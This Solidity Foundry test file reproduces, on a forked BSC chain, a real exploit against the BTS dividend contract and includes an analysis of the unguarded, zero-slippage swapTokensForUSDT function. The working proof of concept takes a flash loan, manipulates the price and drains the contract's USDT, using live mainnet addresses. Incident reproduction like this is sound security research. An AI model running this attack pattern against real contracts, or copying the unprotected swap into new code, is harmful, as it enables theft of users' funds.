// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~1.86K USDT (the attacker's profit; the contract's 2,480.58 USDT bought 0.0021 BTCB)
// Attacker : https://bscscan.com/address/0x8954b31fec7c20a99ee6c978703ccea0cfad7e2c
// Attack Contract : https://bscscan.com/address/0xc2f7c6d6bdb6bcc1ce3ed334e1e7719a23fb479e
// Vulnerable Contract : https://bscscan.com/address/0x5a40c1e75c824c3646e3cfd62723619838742a87
// Attack Tx : https://bscscan.com/tx/0xce3776d66f1baf41205dbda3fc05e93fb9ad6f9b000a0a0ca27a9ed61c0adcb0

// @Info
// Vulnerable Contract Code : BTS, an ERC1967 proxy; implementation at the attack 0xbea393c24e5b256699c0f076ff75e80410210114 (unverified, in use 2025-11-01 09:22 to 2025-11-02 08:15 UTC)
// Original implementation, verified : https://bscscan.com/address/0xc8e5a4f782fcc90e7dd7fac10e48ccfc2b2543c8#code (src/BTS.sol line 2013)
// Current implementation 0x71c1022cf99629a0e879a8a22e2c0e3f36583206 declares the function private.
// Alert (no cause given) : https://x.com/DefimonAlerts/status/1984805148892545091

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133111734470922582
//
// BTS is a referral and dividend contract that pays dividends in BTCB. To pay them it swaps its USDT for BTCB with
// swapTokensForUSDT(uint256) (line 2013 of the verified original implementation), which is public with no access check,
// takes any amount up to its USDT balance, and swaps with a minimum out of 0 through the PancakeSwap V2 router. The
// attacker flash-borrows 250,000 USDT from Lista Moolah, buys BTCB with it in the USDT/BTCB pair (the BTCB price goes up
// about 3x), calls swapTokensForUSDT with the contract's whole USDT balance (2,480.58 USDT buy 0.0021 BTCB), and sells
// its BTCB back, which also takes the USDT the contract left in the pair. The attack ran in the constructor of the
// attack contract. The implementation used is not verified: the call is made by selector and behaves as the verified
// original does. The profit equals the attack transaction's to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IBTS {
    function swapTokensForUSDT(uint256 tokenAmount) external returns (uint256);
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract BTS_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant BTCB = IERC20(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IBTS constant BTS = IBTS(0x5A40C1e75C824C3646E3cfd62723619838742A87);

    uint256 constant LOAN = 250_000 ether;

    function setUp() public {
        vm.createSelectFork("bsc", 66_731_288 - 1);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(BTCB), "BTCB");
        vm.label(address(BTS), "BTS");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeRouter");
    }

    function testExploit() public balanceLog {
        // The default test contract address may already hold USDT on BSC, so profit is a difference.
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 btsUsdt = USDT.balanceOf(address(BTS));

        USDT.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), LOAN, "");

        uint256 profit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("BTS USDT before", btsUsdt, 18);
        emit log_named_decimal_uint("BTS USDT after", USDT.balanceOf(address(BTS)), 18);
        emit log_named_decimal_uint("attacker USDT profit", profit, 18);
        assertEq(profit, 1_859_268_148_048_348_022_648);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        USDT.approve(address(ROUTER), type(uint256).max);
        BTCB.approve(address(ROUTER), type(uint256).max);

        // 1. Buy BTCB with the loan: the pair's BTCB price goes up.
        swap(address(USDT), address(BTCB), LOAN);

        // 2. Make BTS swap its whole USDT balance at that price.
        BTS.swapTokensForUSDT(USDT.balanceOf(address(BTS)));

        // 3. Sell the BTCB back; Moolah pulls the loan after this returns.
        swap(address(BTCB), address(USDT), BTCB.balanceOf(address(this)));
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
